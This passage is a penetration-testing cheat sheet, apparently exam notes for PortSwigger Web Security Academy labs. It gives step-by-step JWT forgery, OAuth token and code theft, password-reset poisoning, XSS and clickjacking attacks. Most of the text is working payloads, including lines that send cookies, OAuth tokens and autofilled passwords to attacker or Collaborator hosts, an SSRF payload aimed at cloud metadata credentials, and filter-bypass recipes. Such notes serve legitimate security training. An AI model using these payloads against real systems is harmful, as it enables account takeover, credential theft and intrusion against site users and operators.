kid: ../../../../../../../dev/null
```

**Steps in Burp JWT Editor:**

1. `Keys` → `New Symmetric Key` → `Generate`
2. Field `k` → replace value with empty string `""`
3. Save the key
4. In JWT header change `kid` to `../../../../../../../dev/null`
5. In payload change `sub` to the exact admin username
6. `Sign` → `Don't modify header` → select your key

> **Critical:** verify the exact admin username — `admin`, `administrator`, `Admin` — wrong name = 401. Look in HTML responses, `/etc/passwd`, error messages.

> Server reads `/dev/null` → gets empty string → null byte as HMAC secret. Your signature with empty `k` matches.

**Diagnostics:**
- `Set-Cookie: session=;` in response = server rejected JWT → wrong signature or user doesn't exist
- 401 with "logged in as administrator" message = JWT accepted but wrong username

---

### Attack 2 — Algorithm Confusion (RS256 → HS256)

**When:** server signs with RS256 and its public key is obtainable.

**Idea:** with RS256 the key that verifies (public) differs from the key that signs (private), so knowing the public key gets you nothing. Switch `alg` to HS256 and that separation collapses: HMAC uses **one** key for both roles. The server pulls its RSA public key, uses it as an HMAC secret — and that key is public, so you can sign with it too.

> The flaw is not in the crypto. It is that the server trusts the `alg` field inside the attacker's own token to decide how to verify it.
> Contrast with [Embedded JWK](#attack-5--embedded-jwk-jwk-header): there you supply a key that is entirely yours; here you reuse the server's own key in the wrong role.

#### Step 1 — Obtain the server's public key

Usually exposed as a JWK Set:

```bash
curl https://<target>/jwks.json
curl https://<target>/.well-known/jwks.json
```

```json
{
    "keys": [
        {
            "kty": "RSA",
            "e": "AQAB",
            "kid": "75d0ef47-af89-47a9-9061-7c02a610d5ab",
            "n": "o-yy1wpYmffgXBxhAUJzHHocCuJolwDqql75ZWuCQ_cb33K2vh9mk6GPM9gNN4Y..."
        }
    ]
}
```

Pick the JWK whose `kid` matches the `kid` in your token.

**If no endpoint is exposed:** the key can be derived from **two** JWTs signed by the same key.

```bash
docker run --rm -it portswigger/sig2n <jwt1> <jwt2>
```
Returns candidate keys as base64-encoded PEM — the tool outputs several, try each; only one matches the server's copy. This variant is its own lab (*Algorithm confusion with no exposed key*).

#### Step 2 — Convert the key to the server's exact format

The server verifies with its **local** copy of the key, typically X.509 PEM — not the JWK you downloaded. Your signing key must be byte-identical to it: same format, same trailing newline, same non-printing characters. One byte off and the signature fails.

```
1. JWT Editor Keys → New RSA Key → paste the JWK → select the PEM radio button → copy the PEM
2. Decoder tab → paste the PEM → Encode as Base64 → copy
3. JWT Editor Keys → New Symmetric Key → Generate
4. Replace the "k" value with the Base64-encoded PEM
5. Save
```

> The end state is a **symmetric** key whose `k` is the base64 of the RSA public key in PEM form. The RSA key object was only a converter — you do not sign with it.

#### Step 3 — Modify the JWT

```
header:  "alg": "HS256"
payload: "sub": "administrator"
```

#### Step 4 — Sign with the public key as the HMAC secret

```
Sign → select the symmetric key from Step 2 → Don't modify header
Send → GET /admin
```

**Diagnostics:**
- Signature rejected = format mismatch. Re-copy the PEM (no truncation, keep the trailing newline), re-encode, re-check `k` has no `=` padding issues.
- Multiple keys in the JWK Set = wrong one chosen → match on `kid`.
- Using sig2n = try every candidate key it prints, not just the first.
- `alg` reverted to RS256 in the sent request = `Don't modify header` was not selected.

**Full worked example (PortSwigger — JWT authentication bypass via algorithm confusion):**
```
alg: RS256, sub: wiener
  → curl /jwks.json → JWK
  → New RSA Key (paste JWK) → PEM → Decoder → Base64
  → New Symmetric Key → k = <base64 PEM>
  → alg: HS256, sub: administrator
  → Sign (symmetric key) → Don't modify header
  → GET /admin → GET /admin/delete?username=carlos
```

---

### Attack 3 — alg: none

**When:** old or misconfigured servers.

```json
{"alg": "none"}
```

Remove the signature (keep the trailing dot):
```
eyJhbGciOiJub25lIn0.eyJzdWIiOiJhZG1pbiJ9.
```

> Most modern libraries block `none` — but try variants: `None`, `NONE`, `nOnE`.

---

### Attack 4 — Weak Secret Brute Force

**When:** `alg` is HS256/HS384/HS512. The secret is a developer-chosen string, so it is often short or from a dictionary.

**Idea:** the signature is `HMAC_SHA256(header.payload, SECRET)`. Both sides of that equation are inside the token, so the secret can be guessed offline — no requests to the target, no rate limits.

> Only works for the HMAC family. RS256/ES256/PS256 secrets are private keys — brute force is impossible, use [Algorithm Confusion](#attack-2--algorithm-confusion-rs256--hs256) instead.

#### Step 1 — Crack the secret

Feed the **entire token, all three parts, dots included**. Hashcat needs `header.payload` as the message and the signature as the target hash.

```bash
hashcat -a 0 -m 16500 '<full.jwt.token>' /usr/share/wordlists/jwt.secrets.list

# john
john --wordlist=/usr/share/wordlists/jwt.secrets.list --format=HMAC-SHA256 jwt.txt
```

Wordlists for JWT secrets (rockyou is a poor fit — these are dev strings, not passwords):
```
/usr/share/seclists/Passwords/scraped-JWT-secrets.txt
https://github.com/wallarm/jwt-secrets/blob/master/jwt.secrets.list
```

> **Do not** base64-decode the token first. The HMAC is computed over the base64url strings, not the raw JSON. Decoding breaks the match.
> Do not submit only the signature or only `header.payload` — one half alone is useless.

#### Step 2 — Verify the crack before touching Burp

Confirms the secret and rules out a copy/paste error in the token:

```bash
python3 - <<'EOF'
import hmac, hashlib, base64
T = '<full.jwt.token>'
SECRET = b'secret1'
h, p, s = T.split('.')
calc = base64.urlsafe_b64encode(
    hmac.new(SECRET, f'{h}.{p}'.encode(), hashlib.sha256).digest()
).decode().rstrip('=')
print('MATCH' if calc == s else 'NO MATCH')
EOF
```

#### Step 3 — Build the key in Burp JWT Editor

The JWK `k` field is **base64url of the secret**, not the secret itself. This is the step people get wrong.

```bash
echo -n 'secret1' | base64      # c2VjcmV0MQ==  →  strip '=' padding  →  c2VjcmV0MQ
```

> Use `echo -n`. Without `-n` the trailing newline is encoded into the key and every signature fails.
> Strip `=` padding — JWK uses base64url, not standard base64.

```
1. JWT Editor Keys tab → New Symmetric Key → Generate
2. Replace the "k" field value with your base64url secret
3. OK — the key is saved
```

#### Step 4 — Sign the forged token

```
1. Send the request carrying the JWT to Repeater
2. Open the "JSON Web Token" tab
3. Edit the payload — e.g. "sub": "wiener" → "sub": "administrator"
4. Sign → select your symmetric key → "Don't modify header"
5. Send
```

> **Don't modify header** matters: letting Burp rewrite the header changes `kid`/`alg` and the server rejects the token.

#### Step 5 — Use the privilege

Signing only forges the identity — it does not by itself show anything. Change the request path to the restricted resource:

```
GET /admin           ← the actual goal
GET /my-account      ← still returns 200, looks like nothing happened
```

To browse in the GUI instead, copy the token from the **Raw** tab and replace the `session` cookie via DevTools → Application → Cookies.

**Diagnostics:**
- `Set-Cookie: session=;` in the response = signature rejected → check `k` (leftover `=`, or a newline from `echo` without `-n`)
- Valid signature but redirect to `/login` = wrong username → confirm the exact string (`administrator`, not `admin`)
- Worked before, fails now = `exp` passed → re-login, grab a fresh token, re-sign

**Full worked example (PortSwigger — JWT authentication bypass via weak signing key):**
```
kid: fd06d730-b002-4a78-afc8-39cfd7bdd819, alg: HS256, sub: wiener
  → hashcat -m 16500 → secret1
  → echo -n 'secret1' | base64 → c2VjcmV0MQ
  → JWK k = c2VjcmV0MQ
  → sub: administrator, Sign, Don't modify header
  → GET /admin → GET /admin/delete?username=carlos
```

---
### JWT Header Parameter Injection — jwk / jku / kid

Per the JWS spec only `alg` is mandatory, but JOSE headers usually carry more. Three parameters are attacker-relevant because each one **tells the server which key to verify with** — and all three are inside the token the attacker controls.

| Param | Meaning | Attack |
|-------|---------|--------|
| `jwk` | public key embedded directly in the header | server trusts the embedded key → sign with your own |
| `jku` | URL to fetch a JWK Set from | point it at your server → serve your own key |
| `kid` | ID selecting a key from a set | path traversal (`/dev/null`), SQL injection |

> The secure design is a **whitelist of known public keys**. The bug is a server that takes the key from the token instead of from its own config.

---

### Attack 5 — Embedded JWK (`jwk` header)

**When:** `alg` is RS256 and the server does not restrict which keys it accepts.

**Idea:** `jwk` lets a server embed its public key in the header. A misconfigured server verifies against *whatever* key is in `jwk`. So generate your own RSA pair, sign with your private key, embed the matching public key — the maths checks out, the server accepts.

```json
{
    "kid": "ed2Nf8sb-sD6ng0-scs5390g-fFD8sfxG",
    "typ": "JWT",
    "alg": "RS256",
    "jwk": {
        "kty": "RSA",
        "e": "AQAB",
        "kid": "ed2Nf8sb-sD6ng0-scs5390g-fFD8sfxG",
        "n": "yy1wpYmffgXBxhAUJzHHocCuJolwDqql75ZWuCQ_cb33K2vh9m"
    }
}
```

**Steps in Burp JWT Editor:**

```
1. JWT Editor Keys tab → New RSA Key → Generate
2. Send the request carrying the JWT to Repeater
3. JSON Web Token tab → edit payload: "sub": "administrator"
4. Attack → Embedded JWK → select your RSA key
5. Send → then GET /admin
```

> `Attack → Embedded JWK` is not the same button as `Sign`. It builds the `jwk` header and syncs `kid` in one move.

**Doing it manually:** add the `jwk` object yourself, then set the header's `kid` to match the `kid` inside the embedded JWK. If they disagree the server may look up the wrong key and reject the token — this sync is exactly what the built-in attack automates.

**Diagnostics:**
- Rejected with a valid-looking signature = `kid` mismatch between header and embedded JWK
- Works only after removing `kid` entirely = server resolves `kid` before it looks at `jwk`

> Contrast with [Algorithm Confusion](#attack-2--algorithm-confusion-rs256--hs256): there you reuse the *server's* key in the wrong role, here you supply a key that is entirely your own. Try `jwk` first — it needs no knowledge of the server's key at all.

**Full worked example (PortSwigger — JWT authentication bypass via jwk header injection):**
```
alg: RS256, sub: wiener
  → New RSA Key → Generate
  → sub: administrator
  → Attack → Embedded JWK
  → GET /admin → GET /admin/delete?username=carlos
```

---

### Attack 6 — jku Header Injection (`jku` header)

**When:** `alg` is RS256 and the header carries (or accepts) a `jku` pointing at a key set.

**Idea:** `jku` is a URL the server **fetches** to get its verification keys. `jwk` ships the key inside the token; `jku` ships only a link and makes the server go get it. Host your own JWK Set, point `jku` at it, sign with the matching private key.

```
jwk → key sits in the header          (no outbound request)
jku → header holds a URL only         (server makes an HTTP request to it)
```

The URL must serve a **JWK Set** — a `keys` array, not a bare JWK:

```json
{
    "keys": [
        {
            "kty": "RSA",
            "e": "AQAB",
            "kid": "780eb83b-0b53-4fce-88ae-4e8a78154e9d",
            "n": "yy1wpYmffgXBxhAUJzHHocCuJolwDqql75ZWuCQ_cb33K2vh9m..."
        }
    ]
}
```

The server reads `kid` from the token header, finds the key with the same `kid` in that set, and verifies with it.

**Steps:**

```
1. JWT Editor Keys → New RSA Key → Generate
2. Right-click the key → Copy Public Key as JWK
3. Exploit server:
     File:         /exploit.json
     Content-Type: application/json
     Body:         {"keys":[ <paste JWK> ]}
   → Store
4. Repeater → JSON Web Token tab → header:
     "jku": "https://YOUR-EXPLOIT-SERVER/exploit.json"
   payload: "sub": "administrator"
5. Sign → your RSA key → Don't modify header
6. Send → GET /admin
```

**Diagnostics:**
- **Malformed JSON in the header** — the classic one. Adding `jku` by hand after `"alg": "RS256"` without a trailing comma produces invalid JSON; the server rejects the token before it ever checks the signature. Decode and parse the header before sending:
  ```bash
  echo '<header_b64>' | base64 -d | python3 -m json.tool
  ```
- **Any header edit invalidates the signature** — the signature covers the base64 header, so re-sign after every change, however small.
- **`kid` mismatch** — the token header `kid` must equal the `kid` inside the hosted JWK. A freshly generated key carries its own `kid`, which will differ from the original token's. Sign via `Sign` and Burp syncs it; if editing by hand, copy it across.
- **Path mismatch** — `jku` path must match the exploit server `File` field exactly (`/exploit.json` vs `/jwks.json`).
- **No request in the exploit server access log** = the server never fetched the URL → `jku` is filtered or ignored.

#### Bypassing jku filters

Servers often whitelist their own domain. Parser-differential tricks apply — validation and fetching are frequently done by different parsers:

```
https://YOUR-SERVER/exploit.json?x=target.com        ← query string, try first
https://target.com@YOUR-SERVER/exploit.json          ← userinfo: real host is after @
https://YOUR-SERVER/exploit.json#target.com          ← fragment
https://YOUR-SERVER/exploit.json%23@target.com       ← encoded #
https://target.com.YOUR-SERVER/exploit.json          ← beats startsWith / contains checks
https://YOUR-SERVER/target.com/jwks.json             ← beats naive substring checks
```

> Same logic as [SSRF](#ssrf--server-side-request-forgery) filter bypasses: one parser validates, a different one fetches.

If the filter holds, look for anything on the target domain that returns attacker-controlled content — open redirect, file upload, any endpoint with reflected JSON.

**Full worked example (PortSwigger — JWT authentication bypass via jku header injection):**
```
alg: RS256, kid: 780eb83b-..., sub: wiener
  → New RSA Key → Copy Public Key as JWK
  → exploit server /exploit.json = {"keys":[ JWK ]}
  → header: jku = https://exploit-....exploit-server.net/exploit.json   (mind the comma!)
  → sub: administrator → Sign → Don't modify header
  → GET /admin → GET /admin/delete?username=carlos
```

---

### JWT Methodology — Quick Decision Tree

```
Found JWT?
  ├── Decode → check claims (sub, role, admin, exp)
  ├── Signature verified at all? → tamper sub, leave signature → 200 = done
  ├── alg: none? → try removing signature (keep trailing dot)
  ├── alg: HS256/384/512?
  │     ├── brute force secret (hashcat -m 16500)  ← always try, cheap and offline
  │     └── kid present?
  │           ├── filepath-like → path traversal → /dev/null attack
  │           └── UUID → DB lookup → try SQL injection in kid
  └── alg: RS256/384/512?
        ├── jwk accepted?  → Attack → Embedded JWK      ← try first, needs nothing
        ├── jku accepted?  → host your own JWK Set
        └── public key exposed (/jwks.json)? → algorithm confusion RS256→HS256
```

> `kid` being a UUID does not rule out a weak secret — the two are independent. Crack first, it costs nothing.

**Always check before attacking:**
- Exact admin username — don't guess, find it in HTML/source/error messages
- `exp` — is the token still valid?
- `kid` — UUID (DB lookup) or filepath?

## OAuth Flaws

**When to look for it:** "Log in with Google/social", account linking, any flow with `client_id`, `redirect_uri`, `response_type`, `scope`, `state`, `code`/`access_token`. Stage 1-2.

### Flow basics
```
# authorization code flow:  /authorize?client_id=..&redirect_uri=..&response_type=code&scope=..&state=..
#   → user consents → redirect_uri?code=XXX → app exchanges code for token server-side
# implicit flow:            response_type=token  → token returned straight in the URL fragment
```

### Recon — grab these before anything else
```
# Walk the whole flow through Burp with proxy history open. Note down:
#   client_id            — needed to replay/forge the /auth request yourself
#   redirect_uri         — the ONE value you attack most; how strictly is it checked?
#   response_type        — "code" (auth-code flow) or "token" (implicit → token in #fragment)
#   scope                — openid profile email  → OpenID Connect in play
#   state / nonce        — present? tied to YOUR session? missing = CSRF on the flow
#   /.well-known/openid-configuration   — dynamic registration + userinfo endpoints
# The OAuth server is a SECOND host (oauth-server.net). You can hit /auth directly in a browser.
```

### Attack 1 — Auth bypass via implicit flow (tamper the profile)
Implicit flow returns the token to the client, which then POSTs the profile to its own
`/authenticate`. The server trusts whatever email the client submits.
```
# intercept the final POST after social login and swap the identity:
POST /authenticate
{"email":"carlos@target.com","token":"<your valid token>"}   # victim email, YOUR token
#    server logs you in as whoever the email says → login as victim
```
Lab: *Authentication bypass via OAuth implicit flow.*

### Attack 2 — redirect_uri hijack (steal the code)
If `redirect_uri` is loosely validated, point it at a host you control; the victim's `code`
lands in YOUR access log, you replay it on the real callback.
```
redirect_uri=https://HOST                      # fully open (best case)
redirect_uri=https://HOST/legit-callback       # prefix/suffix tricks if partial match:
redirect_uri=https://legit.com.HOST            redirect_uri=https://legit.com@HOST
redirect_uri=https://HOST/legit.com            redirect_uri=https://legit.com/../HOST
redirect_uri=https://legit.com%2f%2e%2e%2fHOST # encoded ../ to dodge filters
#    deliver the crafted /auth link to the victim → their code hits HOST → replay:
#    https://TARGET/oauth-callback?code=<stolen>
```
Lab: *OAuth account hijacking via redirect_uri.*

### Attack 3 — Stealing tokens via an open redirect in the callback (path traversal)
Used when `redirect_uri` is **strictly** validated (must start with the real callback path)
BUT the app has an open redirect reachable by path-traversing out of the callback dir.
`response_type=token` puts the token in the **fragment**; the open redirect carries the
whole URL (fragment included) to your exploit server.
```
# redirect_uri passes validation (starts with /oauth-callback) then ../ normalises to the
# open-redirect gadget /post/next?path=:
redirect_uri=https://TARGET/oauth-callback/../post/next?path=https://EXPLOIT/exploit
response_type=token
```
Exploit page (two-stage: first send victim to /auth, then on return read the fragment and
forward it to Collaborator / exploit-server log):
```html
<script>
if (!document.location.hash) {
    // stage 1: bounce victim through the OAuth server
    window.location = 'https://OAUTH-SERVER.oauth-server.net/auth?client_id=CLIENT_ID'
      + '&redirect_uri=https://TARGET/oauth-callback/../post/next?path=https://EXPLOIT.exploit-server.net/exploit'
      + '&response_type=token&nonce=399721827&scope=openid%20profile%20email';
} else {
    // stage 2: token is now in OUR fragment → ship it out
    window.location = '/?' + document.location.hash.substr(1);
}
</script>
```
The token arrives in the exploit-server access log as `/?access_token=...`. Then call the API:
```
GET /me  (or /userinfo)   Authorization: Bearer <stolen token>
```
Lab: *Stealing OAuth access tokens via an open redirect.*  **(this is your payload above)**

### Attack 4 — Stealing tokens via a proxy / gadget page
`redirect_uri` strict, no open redirect — but there is a page on the real callback domain that
reflects your input (an XSS/HTML-injection gadget). Register redirect_uri to that page, inject
JS there that reads `location.hash` and exfils it. Same idea as Attack 3 but the "forwarder"
lives on the target instead of being an open redirect.
```
redirect_uri=https://TARGET/<reflected-gadget-page>
# injected JS on that page:
<script>location='https://OAST.oastify.com/?'+document.location.hash.substr(1)</script>
```
Lab: *Stealing OAuth access tokens via a proxy page.*

### Attack 5 — Forced OAuth profile linking (CSRF, no state)
Account-linking flow with no `state` param. Capture YOUR linking `code`, drop the consent so
the code is unused, then CSRF it onto the victim's authenticated session.
```
# 1. start "attach a social profile", capture the GET to /oauth-linking?code=YOURS (drop it)
# 2. host CSRF that forces the victim's browser to spend YOUR code on THEIR session:
<img src="https://TARGET/oauth-linking?code=ATTACKER_CODE">
# 3. your social account is now linked to the victim → log in via social → you're the victim
```
Lab: *Forced OAuth profile linking.*

### Attack 6 — SSRF via OpenID dynamic client registration
If `/.well-known/openid-configuration` exposes a `registration_endpoint`, register a client with
a URI field (`logo_uri`, `jwks_uri`, `sector_identifier_uri`) pointing at an internal target;
the OAuth server fetches it server-side.
```
POST /reg   {"client_name":"x","redirect_uris":["https://HOST"],
             "logo_uri":"http://169.254.169.254/latest/meta-data/iam/security-credentials/admin"}
# then trigger a flow that renders/fetches logo_uri → SSRF response in the page/error
```
Lab: *SSRF via OpenID dynamic client registration.*

> Key checks: is `redirect_uri` an EXACT match or just prefix/substring? is `state` present and
> bound to the session? does the app trust a client-submitted email/profile? is there an open
> redirect or reflected gadget on the callback domain? is dynamic client registration open?

### OAuth — Quick Decision Tree
```
OAuth login / linking?
  ├── redirect_uri loosely validated        → point to HOST (@ / . / path / encoded ../) → steal CODE → replay
  ├── redirect_uri strict + open redirect    → /oauth-callback/../<open-redirect>?path=EXPLOIT + response_type=token
  │                                             → two-stage hash-forward page → steal TOKEN
  ├── redirect_uri strict + reflected gadget → redirect_uri=TARGET/gadget, inject JS reading location.hash
  ├── no state param (linking)               → CSRF forced linking → log in as victim
  ├── implicit / client-submitted profile    → tamper email/user in /authenticate → log in as victim
  └── openid dynamic registration open       → logo_uri/jwks_uri = internal → SSRF
```

> Token vs code, which flow am I in?
> `response_type=token` → implicit, token in **#fragment** (needs JS to read it → hash-forward trick).
> `response_type=code`  → auth-code, `code` in **query string** (lands in server logs / Referer → steal & replay).

## Password Reset Flaws

**When to look for it:** "forgot password" flow, reset tokens, reset links in email. Stage 1 (take over any account). The simulated victim clicks links in emails.

### Attacks
```
# 1. Host header / middleware poisoning — the reset link domain comes from the Host header
POST /forgot-password   (username=victim)
Host: HOST                           # or if validated:
X-Forwarded-Host: HOST
#    victim clicks emailed link → https://HOST/reset?token=XXX → token hits your server

# 2. Password reset token not tied to the user
#    request reset for YOUR account → get valid token → use it with victim's username
POST /reset  {"token":"<your valid token>","username":"carlos","new":"pass"}

# 3. Token leak in response / predictable / no expiry
#    token returned in the reset response body, or sequential, or reusable

# 4. username/email parameter in the reset-submit step
POST /reset?token=<yours>   username=carlos&new-password=pass123
#    token validated but the account to reset is taken from a separate controllable param

# 5. Reset without token (logic)
#    the final POST sets the password but does not re-check the token belongs to that user
```

### Password Reset — Quick Decision Tree
```
Forgot-password flow?
  ├── reset link domain from Host?     → Host / X-Forwarded-Host = HOST → steal token
  ├── username in the reset-submit?    → use YOUR token + victim username
  ├── token predictable/reused/in body?→ take it directly
  └── final step re-checks token?      → if not, swap the user param
```

---

# Client-Side Attacks

## XSS — Cross-Site Scripting

**When to look for it:** any place where user input is reflected in the response — search fields, comments, profile fields, URL parameters, HTTP headers (User-Agent, Referer).

### XSS Contexts — Where Input Lands

| Context                       | Example                 | Break with                    |
| ----------------------------- | ----------------------- | ----------------------------- |
| HTML body                     | `<p>INPUT</p>`          | `<script>alert(1)</script>`   |
| HTML attribute (double quote) | `<input value="INPUT">` | `" onmouseover="alert(1)`     |
| HTML attribute (single quote) | `<input value='INPUT'>` | `' onmouseover='alert(1)`     |
| HTML attribute (unquoted)     | `<input value=INPUT>`   | `onmouseover=alert(1) x=`     |
| JS string (single quote)      | `var x = 'INPUT';`      | `'-alert(1)-'` or `</script>` |
| JS string (double quote)      | `var x = "INPUT";`      | `"-alert(1)-"`                |
| JS string (backtick)          | `var x = \`INPUT\``     | `${alert(1)}`                 |
| URL `href`                    | `<a href="INPUT">`      | `javascript:alert(1)`         |

---

### Reflected XSS

Input reflected immediately in the response. No persistence.

```
1. Find reflection point — search, error messages, URL params
2. Check what context (HTML/JS/attribute)
3. Craft payload to break out of context
4. Verify execution (alert, console.log)
```

**Basic payloads to try first:**
```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
" onmouseover="alert(1)
' onmouseover='alert(1)
```

---

### XSS in JavaScript String Context

Input lands inside a JS string — most common in search features.

```html
<script>
    var searchTerms = 'USER_INPUT';
    document.write('...' + encodeURIComponent(searchTerms) + '...');
</script>
```

**Case 1 — quotes not escaped:**
```javascript
// Input: '-alert(1)-'
var searchTerms = ''-alert(1)-'';  // breaks out, executes alert
```

**Case 2 — single quotes backslash-escaped (`\'`):**

Can't break out of the JS string with `'`. But the HTML parser processes `</script>` **before** the JS parser reads the string. Use this:

```
</script><img src=x onerror=alert(1)>
```

Result in source:
```html
<script>
    var searchTerms = '</script><img src=x onerror=alert(1)>';
    ...
```

HTML parser closes the script tag at `</script>` → the rest renders as HTML → `onerror` fires.

> `encodeURIComponent` doesn't matter here — your payload never reaches it. The script block is already closed at the HTML level.

**Case 3 — template literal (backtick):**
```javascript
var x = `INPUT`
// payload: ${alert(1)}
```

---

### Stored XSS

Input stored in DB, reflected to other users. Higher impact — can target admins.

```
1. Find storage points — comments, profile, messages, file names
2. Inject payload
3. Navigate to where it renders (as another user if possible)
4. Verify execution
```

**Useful payloads for stealing cookies:**
```javascript
<script>fetch('https://<attacker>/?c='+document.cookie)</script>
<img src=x onerror="fetch('https://<attacker>/?c='+document.cookie)">
// On BSCP — use Burp Collaborator URL
```

**Capturing passwords via browser autofill (stored XSS).** Not a keylogger — abuse the victim's password manager. Inject fake `username`/`password` inputs; the browser auto-fills them with saved creds; `onchange` on the password field fires on autofill and exfils them. Confirmed working — post as a blog comment:
```html
<input name=username id=username>
<input type=password name=password onchange="if(this.value.length)fetch('https://COLLAB.oastify.com',{method:'POST',mode:'no-cors',body:username.value+':'+this.value});">
```
> The password field MUST be `type=password` or the browser will not autofill it. `id=username` lets `username.value` resolve in the handler. `mode:'no-cors'` so the POST is not blocked. Poll Collaborator → body is `administrator:<password>` → log in as admin.
> **Lab:** *Exploiting cross-site scripting to capture passwords.*

---

### DOM-based XSS

Source → Sink. Input flows from a DOM source to a dangerous sink without server involvement.

**Common sources:**
```javascript
document.URL
document.location
document.referrer
window.location.hash
window.location.search
```

**Common sinks:**
```javascript
document.write()         // writes raw HTML
innerHTML                // parses HTML
eval()                   // executes JS
setTimeout(string)       // executes string as JS
location.href = input    // open to javascript: URI
```

**How to find:**
1. Search JS files for sinks: `document.write`, `innerHTML`, `eval`, `location`
2. Trace back where the value comes from
3. Control the source → reach the sink

---

### DOM XSS via postMessage

**When to look for it:** objective says "use exploit server to deliver attack" + all obvious input points are sanitized → read JS files.

**How it works:**
```
Exploit server (your iframe) → postMessage → victim's page listener → sink (location.href)
```

**Step 1 — find the listener in JS source:**

Open DevTools → Sources → read all JS files. Look for:
```javascript
window.addEventListener('message', function(e) { ... })
```

**Step 2 — identify the flaw:**

Common pattern — flawed validation with `indexOf`:
```javascript
window.addEventListener('message', function(e) {
    if (e.data.indexOf('http:') !== -1 || e.data.indexOf('https:') !== -1) {
        location.href = e.data;  // sink
    }
});
```

`indexOf` checks if the string exists **anywhere** in the message. Bypass:
```
javascript:print()//http:
```

Passes the check (contains `http:`) → `location.href` receives `javascript:print()` → executes.

**Step 3 — exploit server payload:**
```html
<iframe src="https://TARGET.web-security-academy.net/" onload="this.contentWindow.postMessage('javascript:print()//http:','*')">
```

- `iframe` loads the target page
- `onload` fires → `postMessage` sends payload to the target window
- `'*'` = any origin allowed (targetOrigin)
- Target's listener receives it → passes validation → executes via sink

**Important — message must be a string, not an object:**
```javascript
// WRONG — object won't work with indexOf check
postMessage({url: "javascript:print()"}, '*')

// CORRECT — string
postMessage('javascript:print()//http:', '*')
```

> `indexOf` on an object returns -1 — the check fails and the sink never receives the payload.

**Other dangerous sinks to look for:**
```javascript
location.href = e.data
document.write(e.data)
innerHTML = e.data
eval(e.data)
setTimeout(e.data)
```

**DOM XSS via postMessage — Decision Tree:**
```
Exploit server required?
  └── YES → read all JS files
        └── found addEventListener('message')?
              ├── check validation logic — can it be bypassed?
              │     └── indexOf check → append //http: or //https: to payload
              └── check sink — location.href / innerHTML / eval?
                    └── craft payload for that sink
```

---

### Filter / WAF Bypass

```html
<!-- Case variation -->
<ScRiPt>alert(1)</ScRiPt>
<IMG SRC=x onerror=alert(1)>

<!-- No quotes needed -->
<img src=x onerror=alert(1)>
<svg onload=alert(1)>

<!-- Encode the payload -->
<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>

<!-- Alternative event handlers -->
onmouseover, onfocus, onblur, onresize, onscroll, ontoggle

<!-- No parentheses (some filters block them) -->
<img src=x onerror=alert`1`>
<svg onload=alert`1`>

<!-- Polyglot -->
javascript:"/*'/*`/*\"/*<\/script><\/title><\/textarea><\/style><!--><img src=x onerror=alert(1)>
```

---

### Context breakout & filter-bypass recipes (from practice)

```
# eval'd JSON response (search-results): response is eval'd as JS, NOT HTML — inject JS, not <script>
"};alert(1)//                                   # close object, run, comment
"};location='//HOST/?c='+document.cookie//      # exfil (no-paren-safe)
"-alert(1)}//                                   # expression form

# JS string, quote escaped (server turns " into \"): supply your own backslash (escape-the-escape)
\"-alert(1)}//                                  # works only if backslash itself is not escaped

# broken escapeHTML (.replace('<',...) escapes only the FIRST): prefix a throwaway <>
<><img src=x onerror=alert(1)>                  # the real tag survives the single replace

# input inside <select>/<textarea>/<title>/<style>: close the element first
"></select><img src=1 onerror=alert(1)>

# postMessage sink: JS lands in .src / location
{"type":"load-channel","url":"javascript:print()"}   # iframe.src = url -> javascript: executes
# JSON.parse is SAFE (decoy); the sink is the .url/.src assignment

# SVG animation event (filter bypass — needs <svg> parent)
<svg><animatetransform onbegin=alert(1)>        # also onend/onrepeat, <set>, <animate>

# ( ) blocked
location='//HOST/?c='+document.cookie            # no function call
onerror=alert;throw 1                            # no-paren alert; generic onerror=FN;throw ARG

# . (dot) blocked
"};eval(atob('<base64, no dots>'))//             # base64 alphabet has no dots; decodes at runtime
document['cookie']                               # dot-free property access
String['fromCharCode'](46)                       # a literal dot if truly needed

# keyword blocked (fetch/document/cookie)
eval(atob('<base64>'))  |  document['coo'+'kie']  |  window['document']['cookie']

# cookie-based XSS (value reflected into HTML): cannot set cookie cross-origin —
# make the victim hit a TARGET endpoint that Set-Cookies it, then load the reflecting page (iframe chain)
```

### XSS Methodology — Quick Decision Tree

```
Found reflection?
  ├── What context?
  │     ├── HTML body → <script>alert(1)</script> or <img src=x onerror=alert(1)>
  │     ├── HTML attribute → close attribute + add event handler
  │     ├── JS string
  │     │     ├── quotes not escaped → break string: '-alert(1)-'
  │     │     └── quotes escaped → </script> to break HTML script block
  │     └── URL href → javascript:alert(1)
  ├── Payload blocked?
  │     ├── Check what's filtered (angle brackets? quotes? keywords?)
  │     └── Try encoding, case variation, alternative tags/events
  └── Reflected but not executing?
        └── Check browser console for errors → adjust syntax
```

**Always check after injection:**
- View page source — is your payload in the HTML as-is or modified?
- DevTools Console — any JS errors that tell you what's breaking?
- Network tab — is the request even reaching the server?

## Clickjacking

**When to look for it:** sensitive one-click actions (delete account, change email, confirm) on pages with no/weak frame protection. Lower exam priority.

### Test
```
# framable? missing X-Frame-Options and CSP frame-ancestors
curl -I https://TARGET/account | grep -iE 'x-frame-options|frame-ancestors'
```

### PoC (exploit server)
```html
<style>
  iframe{position:relative;width:700px;height:500px;opacity:0.0001;z-index:2}
  div{position:absolute;top:460px;left:60px;z-index:1}
</style>
<div>Click me</div>
<iframe src="https://TARGET/account"></iframe>
```
> Align the decoy under the real button. For forms needing input, chain with a prefilled URL param. Defeats only apps without `frame-ancestors`/XFO.

### Multistep PoC (two clicks — e.g. Delete account → Yes)

When the action needs a confirmation click, use two decoys with separate positions:
```html
<style>
  iframe{position:relative;width:500px;height:700px;opacity:0.0001;z-index:2}
  .firstClick,.secondClick{position:absolute;z-index:1}
  .firstClick{top:330px;left:50px}      /* over "Delete account" */
  .secondClick{top:285px;left:225px}    /* over "Yes" on the confirm page */
</style>
<div class="firstClick">Click me first</div>
<div class="secondClick">Click me next</div>
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/my-account"></iframe>
```
> PortSwigger starting values: iframe `500x700`; firstClick `top:330 left:50`; secondClick `top:285 left:225`. These are a starting point — tune per lab.

### Alignment workflow (how to actually line it up)
```
1. opacity:0.1  → iframe faintly visible so you can see the real buttons.
2. Store → View exploit. Hover "Click me first": cursor must turn into a HAND over the real
   button. If not, adjust .firstClick top/left.
3. Click it → confirm page loads in the iframe. Hover "Click me next": hand over "Yes".
   If not, adjust .secondClick top/left.
4. Once both align, set opacity:0.0001 (invisible) → Store → Deliver to victim.
```
